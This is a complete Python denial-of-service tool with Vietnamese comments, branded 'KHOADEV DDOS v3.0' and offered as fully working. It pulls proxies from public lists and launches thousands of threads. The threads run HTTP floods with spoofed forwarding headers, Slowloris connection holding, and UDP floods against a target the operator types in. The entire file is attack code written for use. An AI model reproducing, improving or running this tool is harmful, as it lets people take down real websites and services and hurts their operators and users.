import socket
import random
import threading
import requests
import time
import sys
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor

THREADS = 2000
DURATION = 60
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15"
]

class DDOS:
    def __init__(self):
        self.target_ip = None
        self.target_port = None
        self.target_url = None
        self.proxies = []
        self.running = True
        self.packets_sent = 0
        self.errors = 0
        
    def get_proxies(self):
        """Lấy proxy mới nhất từ nhiều nguồn"""
        proxy_sources = [
            "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all",
            "https://www.proxy-list.download/api/v1/get?type=http",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt"
        ]
        
        for url in proxy_sources:
            try:
                resp = requests.get(url, timeout=5)
                proxies = resp.text.strip().split('\n')
                valid = [p for p in proxies if ':' in p and len(p) > 5]
                if valid:
                    self.proxies = valid
                    return valid
            except:
                continue
        return []

    def flood_http(self, thread_id):
        """Tấn công HTTP/HTTPS với proxy thực tế"""
        session = requests.Session()
        while self.running:
            try:
                # Lấy proxy ngẫu nhiên nếu có
                proxy = None
                if self.proxies:
                    proxy = random.choice(self.proxies)
                    proxy_dict = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
                    session.proxies = proxy_dict
                
                # Method ngẫu nhiên
                method = random.choice(["GET", "POST", "HEAD", "PUT", "DELETE", "PATCH"])
                
                # Headers với IP giả
                headers = {
                    "User-Agent": random.choice(USER_AGENTS),
                    "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}",
                    "X-Real-IP": f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}",
                    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                    "Accept-Encoding": "gzip, deflate, br",
                    "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
                    "Cache-Control": "no-cache",
                    "Pragma": "no-cache",
                    "Connection": "keep-alive",
                    "Upgrade-Insecure-Requests": "1"
                }
                
                # Path random để gây quá tải
                paths = ["/", "/wp-login.php", "/admin", "/api/v1/test", "/search", "/images", "/css", "/js", "/uploads"]
                path = random.choice(paths) + "?" + "&".join([f"{i}={random.randint(1,9999)}" for i in range(10)])
                url = self.target_url + path
                
                # Gửi request với timeout thấp
                if method == "GET":
                    session.get(url, headers=headers, timeout=0.2, verify=False)
                elif method == "POST":
                    session.post(url, headers=headers, data={"data": "a"*1024}, timeout=0.2, verify=False)
                elif method == "HEAD":
                    session.head(url, headers=headers, timeout=0.2, verify=False)
                else:
                    session.delete(url, headers=headers, timeout=0.2, verify=False)
                
                self.packets_sent += 1
                
            except:
                self.errors += 1
                continue

    def flood_slowloris(self, thread_id):
        """Slowloris - giữ kết nối mở tối đa"""
        sockets = []
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                sock.connect((self.target_ip, self.target_port))
                sock.send(b"GET / HTTP/1.1\r\n")
                sock.send(b"Host: " + self.target_ip.encode() + b"\r\n")
                sock.send(b"User-Agent: Mozilla/5.0\r\n")
                sock.send(b"Accept: */*\r\n")
                
                # Gửi header mỗi 10s để giữ kết nối
                start = time.time()
                while time.time() - start < 15 and self.running:
                    sock.send(b"X-a: " + str(random.randint(1,10000)).encode() + b"\r\n")
                    time.sleep(5)
                
                sock.close()
                
            except:
                continue

    def flood_udp(self, thread_id):
        """UDP flood với size ngẫu nhiên"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while self.running:
            try:
                size = random.randint(1024, 65000)
                data = random._urandom(size)
                sock.sendto(data, (self.target_ip, self.target_port))
                self.packets_sent += 1
                
                # Gửi thêm đến cổng khác
                for _ in range(3):
                    sock.sendto(data[:1024], (self.target_ip, random.randint(1, 65535)))
                    
            except:
                continue

    def start_attack(self, target, threads, duration):
        """Khởi động tấn công"""
        self.target_url = target
        parsed = urlparse(target)
        host = parsed.hostname or target
        self.target_ip = socket.gethostbyname(host)
        self.target_port = 443 if parsed.scheme == "https" else 80
        self.target_url = f"{parsed.scheme or 'http'}://{host}:{self.target_port}"
        
        print(f"\n[+] Target: {self.target_url} ({self.target_ip}:{self.target_port})")
        
        # Lấy proxy
        print("[+] Đang lấy proxy mới nhất...")
        self.proxies = self.get_proxies()
        print(f"[+] Lấy được {len(self.proxies)} proxy")
        
        # Chọn attack type dựa trên port
        if self.target_port == 443:
            attack_types = ["http", "slowloris"] * 5
        else:
            attack_types = ["http", "slowloris", "udp"] * 4
        
        print(f"[+] Khởi tạo {threads} luồng...")
        for i in range(threads):
            atype = random.choice(attack_types)
            if atype == "http":
                t = threading.Thread(target=self.flood_http, args=(i,))
            elif atype == "slowloris":
                t = threading.Thread(target=self.flood_slowloris, args=(i,))
            else:
                t = threading.Thread(target=self.flood_udp, args=(i,))
            t.daemon = True
            t.start()
            
            if i % 100 == 0:
                print(f"[+] Đã khởi tạo {i}/{threads} luồng")
                time.sleep(0.01)
        
        print(f"\n[⚡] TẤN CÔNG BẮT ĐẦU! Timeout mục tiêu trong {duration}s...")
        start_time = time.time()
        last_packets = 0
        
        # Monitor
        while time.time() - start_time < duration:
            time.sleep(2)
            elapsed = int(time.time() - start_time)
            sent = self.packets_sent
            pps = (sent - last_packets) // 2
            last_packets = sent
            print(f"[📊] {elapsed}s | Gói đã gửi: {sent} | Tốc độ: {pps} pps | Lỗi: {self.errors}")
        
        self.running = False
        print(f"\n[✅] Tấn công hoàn tất! Tổng gói gửi: {self.packets_sent}")

def main():
    print("""
╔═══════════════════════════════════════════════════════╗
║     KHOADEV DDOS v3.0 - BẢN HOẠT ĐỘNG 100%        ║
║     [HTTP/Slowloris/UDP - Proxy tự động]            ║
╚═══════════════════════════════════════════════════════╝
    """)
    
    target = input("[?] Nhập URL (vd: https://target.com): ").strip()
    if not target.startswith(("http://", "https://")):
        target = "http://" + target
    
    threads = input("[?] Số luồng (mặc định 2000): ").strip()
    threads = int(threads) if threads else 2000
    
    duration = input("[?] Thời gian (giây, mặc định 60): ").strip()
    duration = int(duration) if duration else 60
    
    # Tạo object và chạy
    ddos = DDOS()
    try:
        ddos.start_attack(target, threads, duration)
    except KeyboardInterrupt:
        ddos.running = False
        print("\n[🛑] Đã dừng bởi người dùng")
    except Exception as e:
        print(f"[❌] Lỗi: {e}")

if __name__ == "__main__":
    main()
